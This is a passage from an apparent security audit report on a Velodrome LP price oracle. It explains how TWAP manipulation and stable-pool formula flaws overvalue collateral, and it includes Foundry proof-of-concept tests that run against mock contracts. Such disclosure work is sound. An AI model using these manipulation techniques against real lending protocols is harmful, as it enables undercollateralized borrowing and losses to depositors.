`PessimisticVeloSingleOracle` permits deployment with a Chainlink feed for only one pool token (`token0Feed` or `token1Feed` set, the other left zero). When `getTokenPrices()` encounters this configuration, it inverts the output of `getTwapPrice()` to derive the missing token's USD price. Specifically, if `token0` has a Chainlink feed and `token1` does not, the oracle divides the Chainlink USD price of `token0` by the TWAP quote from `token0` to `token1`, treating the result as `token1`'s USD price.

`getTwapPrice()` computes a time-weighted marginal quote by averaging reserve-based marginal prices across Velodrome's stored observations. It samples `points` intervals from the pool's cumulative reserve history and calculates the implied exchange rate for a notional 0.01-token input. This value is purely derived from the same pool's reserve observations, with no external bound, minimum liquidity threshold, or deviation check.

Once `getTokenPrices()` establishes both token prices (one from Chainlink, one from the inverted TWAP), `_getFairReservesPricing()` uses them to compute the LP token's USD value via the constant-product square-root formula for volatile pools or the stable-swap curve for stable pools. The fair-reserve calculation protects against spot-reserve manipulation by pricing the LP token as if reserves were balanced, but it does not protect against manipulation of the input token prices themselves.

An attacker can trade against the Velodrome pool to skew the reserve ratio recorded in observations. If the attacker increases the reserve of the priced token relative to the unpriced token and sustains that ratio across the observation window, `getTwapPrice()` will return a smaller amount of the unpriced token per unit of the priced token. The inversion in `getTokenPrices()` then produces a higher USD price for the unpriced token. That inflated price flows into `_getFairReservesPricing()`, raising the reported LP value.

For downstream lending systems that call `getCurrentPoolPrice(false)`, the manipulated price is immediately consumable. If the system uses pessimistic pricing (`getCurrentPoolPrice(true)`), an approved operator must call `updatePrice()` during the manipulated window, allowing the inflated value to become the recorded daily low. In either case, a borrower can lock LP collateral and draw debt against an overvalued price, leaving the system undercollateralized when the TWAP normalizes.

### Impact Explanation
Although the oracle itself does not custody funds, it is designed to price collateral for borrowing systems. When a single-feed Velodrome LP oracle is integrated by a lending protocol, an attacker who manipulates the pool TWAP can inflate the missing token's derived USD price and therefore the LP token price. The proof of concept demonstrated a four-fold LP overvaluation: a fair $2 LP token was reported as $8 after manipulated observations skewed the derived token price from $1 to $16. A borrower could deposit LP collateral, pass a 150% collateralization check under the inflated price, and extract debt that became deeply unsafe once the TWAP normalized, resulting in bad debt for the protocol.

### Likelihood Explanation
This path requires deployment with exactly one Chainlink feed, which is an explicit configuration choice. While any trader can influence Velodrome observations, profitable exploitation demands sustaining an economically meaningful reserve skew over the full observation window and defending against arbitrage. The proof of concept directly sets mock observations rather than executing real swaps, so it validates the oracle math but abstracts manipulation cost. In-repository relayers use pessimistic pricing, where an attacker would need the inflated value to become a recorded daily low through approved updates.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-346](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L346)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
  }
```
</details>

  - `getTwapPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:349-363](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L349-L363)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-452](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L452)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = FixedPointMathLib.sqrt(reserve0 * reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      fairReservesPricing = (2 * p * k) / (1e8 * poolContract.totalSupply());
    }
```
</details>

  - `_getFairReservesPricing()`

### Recommendation
For borrowable collateral, require independent external price feeds for both LP underlying tokens. If single-feed mode must remain available, gate eligible pools with conservative minimum-liquidity requirements and cap the TWAP-derived price against an independent reference or strict rate-of-change and deviation bounds. Require collateral consumers to use pessimistic pricing with reliable updates, and document that single-feed deployments carry higher manipulation risk.

Consider adding a maximum deviation parameter that compares the derived token price to a historical or secondary reference before allowing the LP token to be used as collateral. Alternatively, restrict single-feed mode to read-only price queries and reject it for any collateral valuation path.

### Proof-of-Concept
<details>
<summary>`test/poc/SingleFeedTwapOvervaluePoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {PoCBase, MockChainlinkFeed, MockVeloPool} from './PoC.t.sol';

/// @notice PoC: with only one Chainlink feed, the oracle prices the missing token from the same Velodrome pool TWAP.
///         A normal reserve-skewing trade sustained across the observation window therefore inflates both the derived
///         token price and the LP collateral price.
contract SingleFeedTwapOvervaluePoC is PoCBase {
  uint256 internal constant FAIR_USDC_RESERVE = 1_000_000e6;
  uint256 internal constant FAIR_UNFED_RESERVE = 1_000_000e18;
  uint256 internal constant MANIPULATED_USDC_RESERVE = 4_000_000e6;
  uint256 internal constant MANIPULATED_UNFED_RESERVE = 250_000e18;
  uint256 internal constant LP_SUPPLY = 1_000_000e18;
  uint256 internal constant MIN_COLLATERAL_RATIO_BPS = 15_000; // 150%

  function test_singleFeedTwapManipulationOvervaluesLpCollateral() public {
    _mockSequencerUp();

    MockVeloPool pool = _newMockPool(USDC, VELO, false, 1e6, 1e18);
    pool.setTotalSupply(LP_SUPPLY);
    MockChainlinkFeed usdcFeed = _newFeed(1e8); // token0 has an external $1 feed; token1 intentionally has no feed

    PessimisticVeloSingleOracle oracle = _deployOracle(address(pool), address(usdcFeed), address(0), POINTS);

    // Unmanipulated market: 1 USDC ~= 1 unfed token. The LP is worth about $2 per LP token.
    pool.setConstantObservations(FAIR_USDC_RESERVE, FAIR_UNFED_RESERVE, POINTS + 1);
    (uint256 fairUsdcPrice, uint256 fairUnfedPrice) = oracle.getTokenPrices();
    uint256 fairLpPrice = oracle.getCurrentPoolPrice(false);

    assertEq(fairUsdcPrice, 1e8);
    assertEq(fairUnfedPrice, 1e8);
    assertEq(fairLpPrice, 2e8);

    // Attacker buys the unfed token with USDC and keeps the pool around 4,000,000 USDC / 250,000 unfed tokens
    // for the oracle's observation window. This preserves the constant-product invariant approximately, but the
    // self-referential TWAP now says the unfed token is scarce/expensive: 1 USDC quotes only 0.0625 unfed tokens.
    pool.setConstantObservations(MANIPULATED_USDC_RESERVE, MANIPULATED_UNFED_RESERVE, POINTS + 1);
    (, uint256 manipulatedUnfedPrice) = oracle.getTokenPrices();
    uint256 manipulatedLpPrice = oracle.getCurrentPoolPrice(false);

    assertEq(manipulatedUnfedPrice, 16e8); // derived from the manipulated pool itself: $16 instead of $1
    assertEq(manipulatedLpPrice, 8e8); // LP collateral is overvalued 4x, despite unchanged reserve product
    assertEq(manipulatedLpPrice / fairLpPrice, 4);

    // Concrete impact in the documented SAFE-style health equation: borrowing against the inflated oracle price
    // passes a 150% collateralization check, but the same debt is deeply unsafe once the TWAP normalizes.
    uint256 lockedLpCollateral = 100e18;
    uint256 debtMintedAtManipulatedPrice = (_maxDebt(lockedLpCollateral, manipulatedLpPrice) * 90) / 100;

    assertTrue(_isSafe(lockedLpCollateral, debtMintedAtManipulatedPrice, manipulatedLpPrice));
    assertFalse(_isSafe(lockedLpCollateral, debtMintedAtManipulatedPrice, fairLpPrice));
    assertGt(debtMintedAtManipulatedPrice, _maxDebt(lockedLpCollateral, fairLpPrice) * 3);
  }

  function _maxDebt(uint256 collateralWad, uint256 price8) internal pure returns (uint256 maxDebt8) {
    maxDebt8 = (((collateralWad * price8) / 1e18) * 10_000) / MIN_COLLATERAL_RATIO_BPS;
  }

  function _isSafe(uint256 collateralWad, uint256 debt8, uint256 price8) internal pure returns (bool safe) {
    uint256 collateralValue8 = (collateralWad * price8) / 1e18;
    safe = collateralValue8 * 10_000 >= debt8 * MIN_COLLATERAL_RATIO_BPS;
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/SingleFeedTwapOvervaluePoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that a single-feed Velodrome LP oracle can overvalue collateral. The mocked pool TWAP is skewed from a fair 1 USDC : 1 unfed token state to 4,000,000 USDC : 250,000 unfed tokens. The real oracle then derives the unfed token price as $16 instead of $1 and returns an LP price of $8 instead of $2, a 4x overvaluation. A SAFE-style collateralization check passes under the manipulated price but fails once the oracle price normalizes.

<a id="m-04-stable-lp-pricing-overvalues-depegged-velodrome-stable-pools"></a>

## <span style="color:#eab308; font-weight:700;">M-04</span> Stable LP pricing overvalues depegged Velodrome stable pools

Status: <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
The stable LP pricing formula in `_calculate_stable_lp_token_price()` applies an equal external-value reserve condition that does not match Velodrome's stable invariant economics. When underlying token prices diverge from parity, the function overvalues LP collateral by failing to enforce the marginal-price constraint required by the stable curve, allowing borrowers to receive excess borrowing power during depeg conditions.

### Description
The oracle computes stable LP token value using a closed-form formula that assumes fair reserves satisfy `price0 * reserve0 = price1 * reserve1`. This condition is appropriate for constant-product pools but not for Velodrome stable pools, which use the invariant `x³y + y³x = k`. For this invariant, arbitrage-constrained fair reserves must satisfy the marginal-price derivative condition:

```text
price0 / price1 = (3x²y + y³) / (x³ + 3xy²)
```

At a 1:1 external price ratio, both approaches yield identical results. However, when token prices diverge—such as during a legitimate depeg where one stablecoin trades at $2 and another at $1—the equal-value approach inflates the LP valuation. The function first computes:

```text
fair = k * price0³ * price1³ / (price0² + price1²)
lpPrice = 2 * (fair^(1/4)) / totalSupply
```

This mathematical construction implicitly selects reserves where both sides have equal external value rather than solving for the reserve ratio that satisfies the stable curve's marginal-price equilibrium. Because the oracle feeds collateral valuation decisions, positions using affected stable LP tokens as collateral can receive inflated borrowing power precisely when price divergence increases collateral risk.

The PoC demonstrates that with a 2:1 price ratio and invariant `k = 2`, the oracle returns a price more than 8% above the derivative-correct fair value. The inflated price also propagates through `updatePrice()` and is stored by the pessimistic daily-low path, ensuring downstream collateral consumers see the same overvaluation.

### Impact Explanation
Borrowers depositing affected Velodrome stable LP tokens as collateral can extract excess borrowing power when the underlying assets diverge in price. Liquidations may be delayed because positions appear healthier than their true market-adjusted value supports, and if liquidated collateral is sold at real market prices, the protocol may realize bad debt. The overvaluation grows with price divergence, creating the largest collateral risk during market stress events such as stablecoin depegs. The magnitude depends on the deployed stable pools, actual price divergence, and downstream collateral factors, but the demonstrated 8% overvaluation translates directly to inflated borrowing power for any LP collateral subject to the vulnerable pricing path.

### Likelihood Explanation
The vulnerable code is reachable through public pricing functions and does not require compromising external systems. Exploitation requires an affected Velodrome stable pool to be accepted as collateral and the two underlying token prices to materially diverge, such as during a legitimate depeg. These are plausible market and deployment conditions rather than adversarial manipulation.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:482-505](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L482-L505)

</summary>

```solidity
  function _calculate_stable_lp_token_price(
    uint256 total_supply,
    uint256 price0,
    uint256 price1,
    uint256 reserve0,
    uint256 reserve1,
    uint256 priceDecimals
  ) internal pure returns (uint256) {
    uint256 k = _getK(reserve0, reserve1);
    // fair_reserves = ( (k * (price0 ** 3) * (price1 ** 3)) )^(1/4) / ((price0 ** 2) + (price1 ** 2));
    price0 *= 1e18 / (10 ** priceDecimals); // convert to 18 dec
    price1 *= 1e18 / (10 ** priceDecimals);
    uint256 a = FixedPointMathLib.rpow(price0, 3, 1e18); // keep same decimals as chainlink
    uint256 b = FixedPointMathLib.rpow(price1, 3, 1e18);
    uint256 c = FixedPointMathLib.rpow(price0, 2, 1e18);
    uint256 d = FixedPointMathLib.rpow(price1, 2, 1e18);

    uint256 fair = FixedPointMathLib.mulDivDownFullPrecision(k, FixedPointMathLib.mulWadDown(a, b), c + d);

    // each sqrt divides the num decimals by 2. So need to replenish the decimals midway through with another 1e18
    uint256 frth_fair = FixedPointMathLib.sqrt(FixedPointMathLib.sqrt(fair * 1e18) * 1e18); // number of decimals is 18

    return 2 * ((frth_fair * (10 ** priceDecimals)) / total_supply); // converts to chainlink decimals
  }
```
</details>

  - `_calculate_stable_lp_token_price()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:507-515](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L507-L515)

</summary>

```solidity
  function _getK(uint256 x, uint256 y) internal pure returns (uint256) {
    //x, n, scalar
    uint256 x_cubed = FixedPointMathLib.rpow(x, 3, 1e18);
    uint256 newX = FixedPointMathLib.mulWadDown(x_cubed, y);
    uint256 y_cubed = FixedPointMathLib.rpow(y, 3, 1e18);
    uint256 newY = FixedPointMathLib.mulWadDown(y_cubed, x);

    return newX + newY; // 18 decimals
  }
```
</details>

  - `_getK()`

### Recommendation
Replace the equal-value closed form with stable-invariant-aware fair-reserve pricing. Solve for the reserve ratio satisfying the marginal-price derivative condition, then recover reserves from the invariant and compute LP value as the sum of external-value weighted reserves divided by total supply:

1. Compute the external price ratio `q = price0 / price1`.
2. Solve for the reserve ratio `r = x / y` satisfying:
   ```text
   q = (3r² + 1) / (r³ + 3r)
   ```
   using a bounded binary search or carefully tested Newton method with convergence guarantees.
3. Recover reserves from:
   ```text
   k = x³y + y³x = y⁴(r³ + r)
   y = (k / (r³ + r))^(1/4)
   x = r * y
   ```
4. Return:
   ```text
   lpPrice = (price0 * x + price1 * y) / totalSupply
   ```

This aligns the oracle with Velodrome's stable curve economics and removes the overvaluation during price divergence. Add regression tests covering depegged price ratios to verify correctness across a range of market conditions. If a bounded iterative solver introduces unacceptable gas overhead, consider a proven conservative lower-bound approximation that never exceeds the true stable-invariant fair value.

### Proof-of-Concept
<details>
<summary>`test/poc/PoC_StableLpOvervaluation.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {FixedPointMathLib} from '@libraries/FixedPointMathLib.sol';
import {PoCBase, MockChainlinkFeed, MockVeloPool} from './PoC.t.sol';

/// @notice PoC for: stable LP fair-reserve pricing overvalues depegged pools.
/// @dev Uses the project PoC mock harness and the real PessimisticVeloSingleOracle.
contract PoC_StableLpOvervaluation is PoCBase {
  uint256 internal constant WAD = 1e18;

  function test_stableLpFairReserveFormulaOvervaluesDepeggedPool() public {
    // Realistic depeg setup: a stable Velodrome-style pool starts balanced,
    // but Chainlink reports token0 worth $2 and token1 worth $1.
    vm.warp(10 days);
    _mockSequencerUp();

    MockVeloPool pool = _newMockPool(address(0x1000), address(0x2000), true, WAD, WAD);
    pool.setConstantObservations(1e18, 1e18, POINTS + 1);
    pool.setTotalSupply(1e18);

    MockChainlinkFeed token0Feed = _newFeed(2e8);
    MockChainlinkFeed token1Feed = _newFeed(1e8);
    PessimisticVeloSingleOracle oracle =
      _deployOracle(address(pool), address(token0Feed), address(token1Feed), POINTS);

    uint256 oraclePrice = oracle.getCurrentPoolPrice(false);
    uint256 correctInvariantPrice = _stableInvariantCorrectPrice(1e18, 1e18, 1e18, 2e8, 1e8);

    // The implemented closed form chooses equal external-value reserves.  For
    // the stable invariant, the arbitrage-constrained fair reserves must
    // instead satisfy the marginal-price condition.  The result is material
    // overvaluation of the LP token under divergence/depeg.
    assertGt(oraclePrice, correctInvariantPrice);
    assertGt((oraclePrice * 10_000) / correctInvariantPrice, 10_800); // >8% too high

    // Pessimistic pricing stores the same flawed value as the daily low, so the
    // issue also propagates through the path expected by collateral consumers.
    oracle.setOperator(address(this), true);
    oracle.updatePrice();
    uint256 pessimisticPrice = oracle.getCurrentPoolPrice(true);
    assertEq(pessimisticPrice, oraclePrice);
    assertGt(pessimisticPrice, correctInvariantPrice);

    // Concrete collateral impact: at a representative 75% collateral factor,
    // one LP gets strictly more borrowing power than the invariant-correct
    // valuation supports.
    uint256 oracleBorrowPower = (oraclePrice * 75) / 100;
    uint256 correctBorrowPower = (correctInvariantPrice * 75) / 100;
    assertGt(oracleBorrowPower, correctBorrowPower + 15_000_000); // >$0.15 per LP, 8 decimals
  }

  function _stableInvariantCorrectPrice(
    uint256 reserve0,
    uint256 reserve1,
    uint256 totalSupply,
    uint256 price0,
    uint256 price1
  ) internal pure returns (uint256) {
    uint256 k = _getK(reserve0, reserve1);
    uint256 externalPriceRatio = FixedPointMathLib.mulDivDown(price0, WAD, price1);
    uint256 reserveRatio = _solveReserveRatio(externalPriceRatio); // x / y, WAD scaled
    uint256 y = _solveYForK(k, reserveRatio);
    uint256 x = FixedPointMathLib.mulWadDown(reserveRatio, y);

    return FixedPointMathLib.mulDivDown(price0, x, totalSupply)
      + FixedPointMathLib.mulDivDown(price1, y, totalSupply);
  }

  /// @dev Solve p0/p1 = (3*x^2*y + y^3) / (x^3 + 3*x*y^2).
  ///      With r=x/y, this is p0/p1 = (3*r^2 + 1) / (r^3 + 3*r).
  function _solveReserveRatio(uint256 targetRatio) internal pure returns (uint256) {
    require(targetRatio >= WAD, 'PoC only needs token0 >= token1');

    uint256 lo = 1; // ratio tends to infinity near zero
    uint256 hi = WAD; // ratio is exactly 1 at x == y
    for (uint256 i; i < 200; ++i) {
      uint256 mid = (lo + hi) / 2;
      uint256 marginalRatio = _stableMarginalRatio(mid);
      if (marginalRatio > targetRatio) {
        lo = mid;
      } else {
        hi = mid;
      }
    }
    return (lo + hi) / 2;
  }

  function _solveYForK(uint256 k, uint256 reserveRatio) internal pure returns (uint256) {
    uint256 lo;
    uint256 hi = WAD;
    while (_getK(FixedPointMathLib.mulWadDown(reserveRatio, hi), hi) < k) {
      hi *= 2;
    }

    for (uint256 i; i < 200; ++i) {
      uint256 mid = (lo + hi) / 2;
      uint256 x = FixedPointMathLib.mulWadDown(reserveRatio, mid);
      if (_getK(x, mid) <= k) {
        lo = mid;
      } else {
        hi = mid;
      }
    }
    return lo;
  }

  function _stableMarginalRatio(uint256 r) internal pure returns (uint256) {
    uint256 r2 = FixedPointMathLib.mulWadDown(r, r);
    uint256 r3 = FixedPointMathLib.mulWadDown(r2, r);
    uint256 numerator = 3 * r2 + WAD;
    uint256 denominator = r3 + 3 * r;
    return FixedPointMathLib.mulDivDown(numerator, WAD, denominator);
  }

  function _getK(uint256 x, uint256 y) internal pure returns (uint256) {
    uint256 xCubed = FixedPointMathLib.rpow(x, 3, WAD);
    uint256 yCubed = FixedPointMathLib.rpow(y, 3, WAD);
    return FixedPointMathLib.mulWadDown(xCubed, y) + FixedPointMathLib.mulWadDown(yCubed, x);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/PoC_StableLpOvervaluation.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that the real PessimisticVeloSingleOracle overvalues a depegged stable LP. With token0 priced at $2 and token1 at $1, the oracle's stable LP price is more than 8% above the invariant-correct fair value. The inflated value also propagates through updatePrice() and getCurrentPoolPrice(true), showing that pessimistic daily-low pricing stores the same flawed price.

<a id="m-05-pessimistic-lp-pricing-omits-sequencer-grace-checks-and-reuses-pre-outage-lows"></a>

## <span style="color:#eab308; font-weight:700;">M-05</span> Pessimistic LP pricing omits sequencer grace checks and reuses pre-outage lows

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#eab308; font-weight:600;">Medium</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The oracle's pessimistic pricing path returns cached daily-low LP prices without checking whether the Optimism sequencer is within its one-hour post-recovery grace period. During that window, live Chainlink-backed pricing and operator updates are blocked, but the pessimistic path can serve pre-outage collateral values that may no longer reflect current market conditions.

### Description
`PessimisticVeloSingleOracle` implements dual pricing modes: current fair-reserves pricing backed by live Chainlink feeds, and pessimistic pricing based on stored daily lows. The Chainlink path includes sequencer-status validation in `getChainlinkPrice()` at `PessimisticVeloSingleOracle.sol:272-312`, which reverts when the sequencer reports as down or when fewer than 3,600 seconds have elapsed since recovery. `_getFairReservesPricing()` depends on `getTokenPrices()`, which in turn depends on `getChainlinkPrice()`, so both current pricing via `getCurrentPoolPrice(false)` and operator-driven daily-low refreshes via `updatePrice()` are blocked during the grace period.

The pessimistic path operates independently. When `getCurrentPoolPrice(true)`, `getCurrentVaultPriceV2(..., true)`, or `getCurrentVaultPriceV3(..., true)` are called, the oracle routes to `_getAdjustedPrice()` at lines 401-428, which reads only `dailyLow` and `dailyUpdates` from storage. This helper performs no sequencer status check, no grace-period validation, and no timestamp comparison against the last sequencer recovery. As a result, a daily low recorded before an outage remains callable immediately after sequencer recovery, even though Chainlink-dependent pricing is deliberately unavailable during that same period.

Because `updatePrice()` is also gated by the sequencer check, operators cannot record a new lower value reflecting market movement during the outage until the grace period expires. The in-repository `AbstractVeloVaultRelayer` calls `getCurrentPoolPrice(true)` and reports the result with `validity=true`, so downstream collateral consumers can receive a stale pre-outage price during the exact window where the protocol treats Chainlink data as unsafe.

### Impact Explanation
A collateral consumer relying on pessimistic LP pricing can accept a stale daily-low value during the Optimism sequencer grace period. If the underlying asset prices fell materially during the outage, positions may be granted excessive borrowing capacity against collateral that is now worth less under current market conditions. Once the grace period ends and the oracle can be refreshed, the true lower price will surface, potentially leaving those positions undercollateralized and creating bad debt. The in-repository relayer propagates the stale value as valid, so the risk extends to any integration that does not independently pause during sequencer recovery.

### Likelihood Explanation
The vulnerable code paths are reachable without elevated privileges, and the in-repository relayer always uses pessimistic pricing. However, profitable exploitation requires a real Optimism sequencer outage and recovery, a usable pre-outage daily low, adverse market movement before operators can refresh the oracle, and a collateral consumer that remains open during the one-hour grace window. These conditions are uncommon and largely outside attacker control.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:217-228](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L217-L228), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:238-249](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L238-L249), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:258-263](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L258-L263)

</summary>

```solidity
  function getCurrentVaultPriceV3(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
    IERC4626 vault = IERC4626(_vault);
    address _pool = vault.asset();
    if (_pool != pool) {
      revert WrongVaultForPool();
    }

    if (_usePessimisticPricing) {
      return (_getAdjustedPrice(_pool) * vault.convertToAssets(DECIMALS)) / DECIMALS;
    } else {
      return (_getFairReservesPricing(_pool) * vault.convertToAssets(DECIMALS)) / DECIMALS;
    }

... [lines 229-237 truncated]

  function getCurrentVaultPriceV2(address _vault, bool _usePessimisticPricing) external view returns (uint256) {
    IYearnVaultV2 vault = IYearnVaultV2(_vault);
    address _pool = vault.token();
    if (_pool != pool) {
      revert WrongVaultForPool();
    }

    if (_usePessimisticPricing) {
      return (_getAdjustedPrice(_pool) * ShareValueHelper.sharesToAmount(_vault, DECIMALS)) / DECIMALS;
    } else {
      return (_getFairReservesPricing(_pool) * ShareValueHelper.sharesToAmount(_vault, DECIMALS)) / DECIMALS;
    }

... [lines 250-257 truncated]

  function getCurrentPoolPrice(bool _usePessimisticPricing) external view returns (uint256) {
    if (_usePessimisticPricing) {
      return _getAdjustedPrice(pool);
    } else {
      return _getFairReservesPricing(pool);
    }
```
</details>

  - `getCurrentVaultPriceV3()`
  - `getCurrentVaultPriceV2()`
  - `getCurrentPoolPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:401-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L401-L428)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```
</details>

  - `_getAdjustedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:272-312](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L272-L312)

</summary>

```solidity
  function getChainlinkPrice(uint256 _tokenIndex) public view returns (uint256 currentPrice) {
    address feedAddress;
    uint256 heartbeat;
    if (_tokenIndex == 0) {
      feedAddress = token0Feed;
      heartbeat = token0Heartbeat;
    } else {
      feedAddress = token1Feed;
      heartbeat = token1Heartbeat;
    }

    // pull latest data
    (, int256 price,, uint256 updatedAt,) = IChainlinkOracle(feedAddress).latestRoundData();

    // if a price is older than our preset heartbeat, we're in trouble
    if (block.timestamp - updatedAt > heartbeat) {
      revert PriceStale();
    }

    // you mean we can't have negative prices?
    if (price <= 0) {
      revert PriceInvalid();
    }

    // make sure the sequencer is up
    // uint80 roundID int256 sequencerAnswer, uint256 startedAt, uint256 updatedAt, uint80 answeredInRound
    (, int256 sequencerAnswer, uint256 startedAt,,) = sequencerUptimeFeed.latestRoundData();

    // Answer == 0: L2 Sequencer is up
    // Answer == 1: L2 Sequencer is down
    if (sequencerAnswer == 1) {
      revert SequencerDown();
    }

    // Make sure a grace period of one hour has passed after the sequencer is back up.
    uint256 timeSinceUp = block.timestamp - startedAt;
    if (timeSinceUp < 3600) {
      revert GracePeriodNotOver();
    }

    currentPrice = uint256(price);
```
</details>

  - `getChainlinkPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:371-394](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L371-L394)

</summary>

```solidity
  function updatePrice() external {
    // don't let just anyone update deez prices
    if (!operator[msg.sender]) {
      revert NotOperator();
    }
    _updatePrice();
  }

  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }
```
</details>

  - `updatePrice()`
  - `_updatePrice()`

<details>
<summary>

